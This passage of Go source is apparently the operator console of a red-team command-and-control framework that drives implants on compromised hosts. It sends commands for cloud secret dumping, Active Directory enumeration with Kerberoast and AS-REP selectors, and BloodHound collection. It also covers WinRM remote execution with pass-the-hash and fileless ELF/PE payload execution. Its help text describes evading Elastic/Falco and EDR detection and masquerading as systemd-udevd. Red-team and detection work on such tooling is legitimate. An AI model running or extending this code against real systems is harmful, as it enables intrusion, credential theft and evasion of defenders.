			recordLoudOp("cloud --dump-secrets on " + peer)
		}
		cloudCmd := strings.TrimSpace("cloud " + strings.Join(args, " "))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "cloud", "opts="+strings.Join(args, ","))
		}
		fmt.Printf("  %s⟳%s Cloud identity + secret enumeration on %s...\n", tui.Yellow, tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, cloudCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s cloud sent. Report will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "ldap":
		// `ldap --presets` lists the curated preset library locally — no peer,
		// no credentials, no network.
		if len(args) >= 1 && args[0] == "--presets" {
			fmt.Print(recon.FormatPresetList())
			return
		}
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 3 {
			fmt.Printf("  %sUsage:%s ldap %s<host> <user> <pass|nthash|-env> [flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --domain D  --base-dn DN  --ldaps  --starttls  --insecure  --simple-bind  --port N%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      selectors (default all): --kerberoast --asrep --delegation --trusts --laps%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      free query: --query FILTER | --preset NAME [--group CN]  --attrs a,b,c  --limit N  --format json|table|csv%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      mesh proxy: --via PEER[,PEER...]   (forward peer makes the DC connection)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  ldap dc01.corp.local svc_backup -env --domain CORP --laps%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  ldap dc01.corp.local svc_backup -env --preset dcs --format table%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sList presets: ldap --presets  ·  Read-only AD enum (no ticket extraction). -env reads $RD_SMB_CRED.%s\n", tui.Gray, tui.Reset)
			return
		}
		// -env sources the bind credential from the environment (secret is the 3rd
		// token: "<host> <user> <secret>").
		if args[2] == "-env" {
			secret := os.Getenv("RD_SMB_CRED")
			if secret == "" {
				fmt.Println(tui.Err("RD_SMB_CRED not set (needed for -env)"))
				return
			}
			args[2] = secret
		}
		ldapCmd := "ldap " + strings.Join(args, " ")
		// Redact the secret (3rd token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[2] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "ldap "+strings.Join(redacted, " "), "")
		}
		// Free-query / preset output is raw text (table/csv/QueryResult JSON), not
		// an LDAPReport — print it verbatim rather than through the report renderer.
		freeQuery := false
		for _, a := range args {
			if a == "--query" || a == "--preset" {
				freeQuery = true
				break
			}
		}
		fmt.Printf("  %s⟳%s LDAP domain enum of %s%s%s from %s (read-only)...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, ldapCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 11*time.Minute)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s LDAP enum sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if freeQuery {
			fmt.Println(strings.TrimRight(resp, "\n"))
		} else {
			printLDAPResults(resp)
		}

	case "bloodhound", "bh":
		// `bloodhound convert <collection.json>` is an operator-LOCAL, offline
		// conversion (no mesh, no host) — bofhound's `-i/-o` parity. Everything
		// else is a peer command: the rascal dials LDAP from its network position,
		// collects AD + binary security descriptors, converts Go-natively to a
		// BloodHound CE zip, and streams it back to THIS operator's disk (the zip
		// far exceeds the command-response cap, so it rides the file channel).
		if len(args) >= 1 && args[0] == "convert" {
			out, err := runBloodHoundConvert(args[1:])
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(out)
			return
		}
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 3 {
			fmt.Printf("  %sUsage:%s bloodhound %s<host> <user> <pass|nthash|-env> [flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --domain D  --base-dn DN  --ldaps  --starttls  --insecure  --simple-bind  --port N%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      --out PATH (operator-side landing path)  --raw (stream raw collection JSON instead of the CE zip)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      mesh proxy: --via PEER[,PEER...]   (forward peer makes the DC connection)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  bloodhound dc01.corp.local svc_backup -env --domain CORP%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sOffline: bloodhound convert <collection.json> [--out PATH]   (converts a --raw file locally)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sGo-native bofhound: LDAP-only collection + ACL/DACL attack-path edges. -env reads $RD_SMB_CRED.%s\n", tui.Gray, tui.Reset)
			return
		}
		// -env sources the bind credential from the environment (secret is the 3rd
		// token: "<host> <user> <secret>").
		if args[2] == "-env" {
			secret := os.Getenv("RD_SMB_CRED")
			if secret == "" {
				fmt.Println(tui.Err("RD_SMB_CRED not set (needed for -env)"))
				return
			}
			args[2] = secret
		}
		bhCmd := "bloodhound " + strings.Join(args, " ")
		// Redact the secret (3rd token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[2] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "bloodhound "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s BloodHound collection of %s%s%s from %s (LDAP + security descriptors — ACTIVE)...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, bhCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 16*time.Minute)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s BloodHound collection sent. The zip will stream to the operator asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "winrm":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 4 {
			fmt.Printf("  %sUsage:%s winrm %s<host> <user> <pass|nthash|-|-env> [flags] <command...>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --shell cmd|powershell  --https  --port N  --insecure  --basic  --domain D  --timeout SEC  --%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      --kerberos  --realm R  --kdc HOST[:PORT]  --spn SPN  --ccache PATH  --keytab PATH%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  winrm dc01.corp.local admin -env --shell powershell -- Get-Process%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      winrm dc01.corp.local svc 31d6cfe0...089c0 --kerberos --realm CORP.LOCAL --kdc 10.0.0.1 -- whoami%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s⚠ ACTIVE remote exec (authorized lab only). NTLMv2 password OR pass-the-hash, or Kerberos%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  (--kerberos: ccache > keytab > NT hash/overpass-the-hash > password). CredSSP + WMI/DCOM are rest-gaps.%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  -env reads $RD_SMB_CRED.%s\n", tui.Gray, tui.Reset)
			return
		}
		// -env sources the credential from the environment (secret is the 3rd
		// token: "<host> <user> <secret> <command...>").
		if args[2] == "-env" {
			secret := os.Getenv("RD_SMB_CRED")
			if secret == "" {
				fmt.Println(tui.Err("RD_SMB_CRED not set (needed for -env)"))
				return
			}
			args[2] = secret
		}
		winrmCmd := "winrm " + strings.Join(args, " ")
		// Redact the secret (3rd token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[2] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "winrm "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s WinRM exec on %s%s%s from %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, winrmCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 3*time.Minute)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s WinRM exec sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printWinRMResults(resp)

	case "wql":
		// `wql list` / bare `wql` prints the canned-query catalog locally — no
		// peer or credential needed.
		if len(args) == 0 || args[0] == "list" || args[0] == "--list" || args[0] == "-l" {
			fmt.Println(recon.WQLCatalogText())
			return
		}
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 4 {
			fmt.Printf("  %sUsage:%s wql %s<host> <user> <pass|-env> [flags] <canned-name | --raw \"WQL\">%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --namespace N  --format json|list|table|csv|count  --https  --port N  --insecure  --basic  --domain D  --timeout SEC%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  wql dc01.corp.local admin -env av        •   wql 10.0.0.5 svc -env --https --insecure vm-detect%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      wql list  (catalog)   •   wql host user -env --raw \"SELECT Name FROM Win32_Service\"%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s⚠ ACTIVE remote WQL recon over WinRM (authorized lab only). Read-only; DCOM transport is a rest-gap. -env reads $RD_SMB_CRED.%s\n", tui.Gray, tui.Reset)
			return
		}
		// -env sources the credential from the environment (secret is the 3rd token).
		if args[2] == "-env" {
			secret := os.Getenv("RD_SMB_CRED")
			if secret == "" {
				fmt.Println(tui.Err("RD_SMB_CRED not set (needed for -env)"))
				return
			}
			args[2] = secret
		}
		wqlCmd := "wql " + strings.Join(args, " ")
		// Redact the secret (3rd token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[2] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "wql "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s WQL recon on %s%s%s from %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, wqlCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 5*time.Minute)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s WQL recon sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printWQLResults(resp)

	case "run":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}

		// Second option — `run --bof <program> [args…]`: direct-exec the target
		// with NO /bin/sh parent. Quieter process TREE (no shell node, no `sh -c`
		// command-line artifact); it still spawns a child, so process-creation
		// telemetry is unchanged. argv travels as base64(JSON) — lossless, no
		// shell re-tokenization. The rascal runs it in-memory via the execbof
		// object loader where that's compiled in (linux+cgo); on the common
		// CGO_ENABLED=0 build (or a platform with no BOF object) it degrades to
		// a pure-Go native direct-exec with the SAME shell-less tree, and labels
		// which path ran in its output. Either way the shell-less tree is real.
		if len(args) >= 1 && args[0] == "--bof" {
			argv := args[1:]
			if len(argv) == 0 || argv[0] == "" {
				fmt.Printf("  %sUsage:%s run --bof %s<program> [args…]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
				fmt.Printf("  %se.g.  run --bof /usr/bin/id -u   •   run --bof hostname%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %sDirect execve (no shell parent): quieter process tree, but still a child process%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %s(execve/EID1/auditd telemetry unchanged). In-memory BOF on linux+cgo; else%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %snative direct-exec fallback (same shell-less tree) — the rascal labels which ran.%s\n", tui.Gray, tui.Reset)
				return
			}
			blob, merr := json.Marshal(argv)
			if merr != nil {
				fmt.Println(tui.Err("run --bof: " + merr.Error()))
				return
			}
			bofPayload := "runbof " + base64.StdEncoding.EncodeToString(blob)
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "run --bof "+strings.Join(argv, " "), "")
			}
			fmt.Printf("  %s⟳%s run --bof %s%s%s on %s %s(direct execve, no shell)%s...\n", tui.Yellow, tui.Reset, tui.Dim, strings.Join(argv, " "), tui.Reset, tui.Peer(peer), tui.Gray, tui.Reset)
			cmdID, err := client.Send("send", peer, bofPayload)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 35*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("  %s[%s]%s run --bof sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
				if auditLog != nil {
					detail := resp
					if len(detail) > 512 {
						detail = detail[:512] + "..."
					}
					auditLog.Log(audit.EventCommandResult, peer, "run --bof "+strings.Join(argv, " "), detail)
				}
			}
			return
		}

		// Third option — `run --reflect [--as <name>] <local-elf> [args…]`: the
		// LOUDER, any-build counterpart to `--bof`. Reads an OPERATOR-LOCAL ELF,
		// ships its bytes, and the rascal execs it straight from an anonymous
		// in-memory file (memfd) — the payload NEVER touches the target's disk
		// (fileless, MITRE T1620). Works on every Linux build (no cgo, glibc or
		// musl) and runs any complete ELF; the trade-off is a visible
		// memfd/anonymous-inode exec IOC (/proc/<pid>/exe → `memfd:… (deleted)`).
		// `--as <name>` sets a benign memfd name + argv[0] (ps/comm attribution).
		if len(args) >= 1 && (args[0] == "--reflect" || args[0] == "--memfd") {
			rest := args[1:]
			memName := ""
			method := "" // "" = memfd default; tmpfile | keyring select the Linux backing
			if args[0] == "--memfd" {
				method = "memfd"
			}
			// Consume leading flags in any order: --as <name>, --method <m>, and
			// the method shortcuts --memfd / --tmpfile (alias --ghost) / --keyring.
			parsingFlags := true
			for parsingFlags && len(rest) >= 1 {
				switch rest[0] {
				case "--as":
					if len(rest) < 2 {
						fmt.Println(tui.Err("run --reflect: --as needs a <name>"))
						return
					}
					memName = rest[1]
					rest = rest[2:]
				case "--method":
					if len(rest) < 2 {
						fmt.Println(tui.Err("run --reflect: --method needs memfd|tmpfile|keyring"))
						return
					}
					method = strings.ToLower(rest[1])
					rest = rest[2:]
				case "--tmpfile", "--ghost":
					method = "tmpfile"
					rest = rest[1:]
				case "--keyring":
					method = "keyring"
					rest = rest[1:]
				case "--memfd":
					method = "memfd"
					rest = rest[1:]
				default:
					parsingFlags = false
				}
			}
			switch method {
			case "", "memfd", "tmpfile", "keyring":
			default:
				fmt.Println(tui.Err("run --reflect: unknown --method " + method + " (want memfd|tmpfile|keyring)"))
				return
			}
			if len(rest) == 0 || rest[0] == "" {
				fmt.Printf("  %sUsage:%s run --reflect %s[--as <name>] [--method memfd|tmpfile|keyring] <local-image> [args…]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
				fmt.Printf("  %se.g.  run --reflect ./implant.elf   •   run --reflect --method tmpfile --as systemd-udevd ./scan.elf 10.0.0.0/24%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %sFileless full-image exec from memory — nothing hits the target's disk. Auto-detects the%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %spayload: Linux ELF → memfd exec; Windows PE (EXE/DLL, amd64) → in-process reflective load.%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %s--method (Linux ELF only): %smemfd%s = anon tmpfs inode (/proc/exe → memfd:… (deleted), the classic IOC);%s\n", tui.Gray, tui.Cmd("memfd"), tui.Gray, tui.Reset)
				fmt.Printf("  %s  %stmpfile%s (alias %s--ghost%s) = O_TMPFILE anon inode on a REAL fs → bypasses the memfd: signature (Elastic/Falco), Linux ghosting;%s\n", tui.Gray, tui.Cmd("tmpfile"), tui.Gray, tui.Cmd("--ghost"), tui.Gray, tui.Reset)
				fmt.Printf("  %s  %skeyring%s = stage the payload in the kernel keyring (drop-free at rest), then exec from an O_TMPFILE backing.%s\n", tui.Gray, tui.Cmd("keyring"), tui.Gray, tui.Reset)
				fmt.Printf("  %sLOUDER than %srun --bof%s%s: a visible IOC either way (anonymous-inode exec; Windows: unbacked RX memory).%s\n", tui.Gray, tui.Cmd("run --bof"), tui.Reset, tui.Gray, tui.Reset)
				return
			}
			elfPath := rest[0]
			payloadArgv := rest[1:] // args passed to the payload (after argv[0])
			elfBytes, rerr := os.ReadFile(elfPath)
			if rerr != nil {
				fmt.Println(tui.Err("run --reflect: read ELF: " + rerr.Error()))
				return
			}
			// Auto-detect the payload kind from its magic so the same verb serves
			// both platforms: ELF → Linux memfd exec, PE (MZ) → Windows reflective
			// PE load. The bytes ride the same wire field; the rascal picks the
			// right loader by its own build (reflect_linux.go / reflect_windows.go).
			var imgKind string
			switch {
			case len(elfBytes) >= 4 && string(elfBytes[:4]) == "\x7fELF":
				imgKind = "ELF"
			case len(elfBytes) >= 2 && elfBytes[0] == 'M' && elfBytes[1] == 'Z':
				imgKind = "PE"
			default:
				fmt.Println(tui.Err("run --reflect: " + filepath.Base(elfPath) + " is neither an ELF (Linux) nor a PE/MZ (Windows) image — bad magic"))
				return
			}
			argv0 := memName
			if argv0 == "" {
				argv0 = filepath.Base(elfPath)
			}
			// --method applies only to the Linux ELF backing; a PE always runs
			// in-process reflectively, so flag it clearly rather than silently drop.
			if imgKind == "PE" && method != "" && method != "memfd" {
				fmt.Printf("  %s⚠%s --method %s%s%s applies to Linux ELF only; %s is a PE → runs in-process (bof.RunPE) regardless.\n",
					tui.Yellow, tui.Reset, tui.Dim, method, tui.Reset, filepath.Base(elfPath))
			}
			payload := struct {
				ELF    []byte   `json:"elf"`
				Argv   []string `json:"argv"`
				Name   string   `json:"name"`
				Method string   `json:"method,omitempty"`
			}{
				ELF:    elfBytes,
				Argv:   append([]string{argv0}, payloadArgv...),
				Name:   memName,
				Method: method,
			}
			blob, merr := json.Marshal(payload)
			if merr != nil {
				fmt.Println(tui.Err("run --reflect: " + merr.Error()))
				return
			}
			reflPayload := "runrefl " + base64.StdEncoding.EncodeToString(blob)

			// Fail fast on payloads the mesh transport can't carry. A single message
			// is capped at ~2 MiB on the direct stream (pkg/protocol.maxStreamMessage);
			// the GossipSub fallback used for peers without a live direct stream caps
			// near 1 MiB. JSON+base64 expands the ELF ~1.8×, so an oversized image is
			// otherwise dropped SILENTLY in transit (found via live mesh testing).
			const reflectHardCap = 2<<20 - 64<<10 // ~1.94 MiB, under the 2 MiB frame cap
			const reflectSoftCap = 1 << 20        // ~1 MiB GossipSub fallback ceiling
			if len(reflPayload) > reflectHardCap {
				fmt.Println(tui.Err(fmt.Sprintf(
					"run --reflect: %s is too large to ship over the mesh (%d KiB image → %d KiB on the wire, cap ~%d KiB). "+
						"Use a smaller/stripped image (strip -s / upx for ELF), or stage it (deploy) and `run --bof` the on-target path.",
					filepath.Base(elfPath), len(elfBytes)/1024, len(reflPayload)/1024, reflectHardCap/1024)))
				return
			}
			if len(reflPayload) > reflectSoftCap {
				fmt.Printf("  %s⚠%s %s%s%s (%d KiB on the wire) exceeds the ~1 MiB GossipSub fallback — delivery needs a live direct stream to %s and may fail if that peer is reachable only via relay.\n",
					tui.Yellow, tui.Reset, tui.Dim, filepath.Base(elfPath), tui.Reset, len(reflPayload)/1024, tui.Peer(peer))
			}

			// Reflective code loading is a deliberately louder tradecraft choice;
			// surface the OpSec trade-off, then proceed (warnings, not refusals).
			if imgKind == "PE" {
				fmt.Printf("  %s⚠ OPSEC — reflective PE (fileless) exec%s: payload stays off disk, but it runs from\n", tui.Yellow, tui.Reset)
				fmt.Printf("  %s  UNBACKED executable memory (VirtualAlloc→VirtualProtect RX; no image on disk behind the%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %s  start address) — exactly what memory-scanning EDR flags. .NET assemblies won't run here%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  %s  (no hosted CLR); prefer statically-linked native tools. Quieter: %srun --bof%s%s (COFF, in-proc).%s\n", tui.Gray, tui.Cmd("run --bof"), tui.Reset, tui.Gray, tui.Reset)
			} else {
				switch method {
				case "tmpfile":
					fmt.Printf("  %s⚠ OPSEC — reflective (fileless, O_TMPFILE/ghost) exec%s: payload stays off disk. This\n", tui.Yellow, tui.Reset)
					fmt.Printf("  %s  BYPASSES the memfd: signature (Elastic/Falco) — /proc/<pid>/exe → \"<mnt>/#<inode> (deleted)\",%s\n", tui.Gray, tui.Reset)
					fmt.Printf("  %s  a real device, and the exec is open()+execve, not memfd_create(2). Still a visible anonymous-inode%s\n", tui.Gray, tui.Reset)
					fmt.Printf("  %s  exec and comm shows the fd number (rest-gap). Quietest tree: %srun --bof%s%s.%s\n", tui.Gray, tui.Cmd("run --bof"), tui.Reset, tui.Gray, tui.Reset)
				case "keyring":
					fmt.Printf("  %s⚠ OPSEC — reflective (fileless, kernel-keyring stage) exec%s: the payload is staged in the\n", tui.Yellow, tui.Reset)
					fmt.Printf("  %s  kernel session keyring (drop-free, fd-free, revocable at rest; \"user\" key ≤32 KB, \"big_key\" ≤~1 MiB),%s\n", tui.Gray, tui.Reset)
					fmt.Printf("  %s  read back, then exec'd from an O_TMPFILE backing. REST-GAP: the blog's no-execve userland-exec%s\n", tui.Gray, tui.Reset)
					fmt.Printf("  %s  (mmap PT_LOAD + jmp entry) is NOT done here (unsafe from Go's runtime) — this still issues an execve.%s\n", tui.Gray, tui.Reset)
				default:
					fmt.Printf("  %s⚠ OPSEC — reflective (fileless) exec%s: payload stays off disk, but the anonymous-inode\n", tui.Yellow, tui.Reset)
					fmt.Printf("  %s  exec is a visible IOC (memfd_create + exec; /proc/<pid>/exe → memfd:… (deleted)). Quieter memfd-signature%s\n", tui.Gray, tui.Reset)
					fmt.Printf("  %s  bypass: %srun --reflect --method tmpfile%s%s. Quietest tree: %srun --bof%s%s.%s\n", tui.Gray, tui.Cmd("run --reflect --method tmpfile"), tui.Reset, tui.Gray, tui.Cmd("run --bof"), tui.Reset, tui.Gray, tui.Reset)
				}
			}
			methodLabel := method
			if methodLabel == "" {
				methodLabel = "memfd"
			}
			recordLoudOp("run --reflect (fileless " + imgKind + "/" + methodLabel + " exec) " + filepath.Base(elfPath) + " on " + peer)

			label := "run --reflect"
			if imgKind == "ELF" && methodLabel != "memfd" {
				label += " --method " + methodLabel
			}
			label += " " + filepath.Base(elfPath)
			if len(payloadArgv) > 0 {
				label += " " + strings.Join(payloadArgv, " ")
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, label, "")
			}
			sink := methodLabel
			if imgKind == "PE" {
				sink = "reflective PE"
			}
			fmt.Printf("  %s⟳%s %s%s%s on %s %s(%d KiB → %s, fileless)%s...\n", tui.Yellow, tui.Reset, tui.Dim, label, tui.Reset, tui.Peer(peer), tui.Gray, len(elfBytes)/1024, sink, tui.Reset)
			cmdID, err := client.Send("send", peer, reflPayload)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 35*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("  %s[%s]%s run --reflect sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
				if auditLog != nil {
					detail := resp
					if len(detail) > 512 {
						detail = detail[:512] + "..."
					}
					auditLog.Log(audit.EventCommandResult, peer, label, detail)
				}
			}
			return
		}

		// Preserve the exact command line (quotes and all) by stripping only the
		// leading `run` verb off the raw input — ParseInput would drop quoting the
		// remote /bin/sh -c relies on.
		cmdline := strings.TrimSpace(strings.TrimPrefix(strings.TrimSpace(input), "run"))
		if cmdline == "" {
			fmt.Printf("  %sUsage:%s run %s<command> [args…]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %se.g.  run whoami   •   run \"cat /etc/os-release\"   •   run ps aux%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sOne-shot OS shell exec on the agent (stdout+stderr). ~30s cap, 1 MiB output cap.%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sExplicit form — bypasses module-name shadowing (run ps / run scan / run persist).%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sQuieter tree:%s run --bof %s<program> [args…]%s — direct execve, no /bin/sh parent (any build; still a child process)\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %sFileless (louder):%s run --reflect %s[--as <name>] [--method memfd|tmpfile|keyring] <local-image> [args…]%s — full ELF / Windows PE from memory; nothing on disk (tmpfile = memfd-signature bypass / Linux ghosting)\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			return
		}

		// OpSec: if this looks like an attempt to get an interactive/reverse shell,
		// surface the Sliver-style rationale — then proceed (warnings, not refusals).
		if interactive, why := looksInteractive(cmdline); interactive {
			fmt.Printf("  %s⚠ OPSEC — interactive/shell invocation detected%s (%s)\n", tui.Yellow, tui.Reset, why)
			fmt.Printf("  %s• The mesh is store-and-forward (one-shot request/response): there is NO PTY/stdin%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  channel, so a bare interpreter blocks on stdin and is KILLED at the ~30s exec cap.%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s• Spawning a real interpreter is LOUD: process-creation telemetry (Sysmon EID 1 /%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  Windows 4688 / Linux auditd execve), an anomalous implant→shell parent-child, and%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  PowerShell script-block logging (4104). It surrenders the implant's own evasion.%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s• Prefer one-shot %srun <cmd>%s%s (whoami, id, cat …), or pivot with %ssocks%s%s and drive an%s\n", tui.Gray, tui.Cmd("run <cmd>"), tui.Reset, tui.Gray, tui.Cmd("socks"), tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %s  interactive session from your own tooling over the tunnel (a true PTY channel is a%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  documented rest-gap — libp2p supports duplex streams like socks/screen, not wired here).%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sProceeding anyway.%s\n", tui.Dim, tui.Reset)
			recordLoudOp("run interactive/shell (" + why + ") on " + peer)
		}

		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "run "+cmdline, "")
		}
		fmt.Printf("  %s⟳%s run %s%s%s on %s...\n", tui.Yellow, tui.Reset, tui.Dim, cmdline, tui.Reset, tui.Peer(peer))
		// >30s so the operator sees the agent's own timeout/kill rather than the
		// wait expiring first.
		cmdID, err := client.Send("send", peer, "run "+cmdline)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 35*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s run sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
			if auditLog != nil {
				detail := resp
				if len(detail) > 512 {
					detail = detail[:512] + "..."
				}
				auditLog.Log(audit.EventCommandResult, peer, "run "+cmdline, detail)
			}
		}

	case "discover":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		fmt.Printf("  %s⟳%s Discovering lateral targets on %s...\n", tui.Yellow, tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "discover", "")
		}
		cmdID, err := client.Send("send", peer, "discover")
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
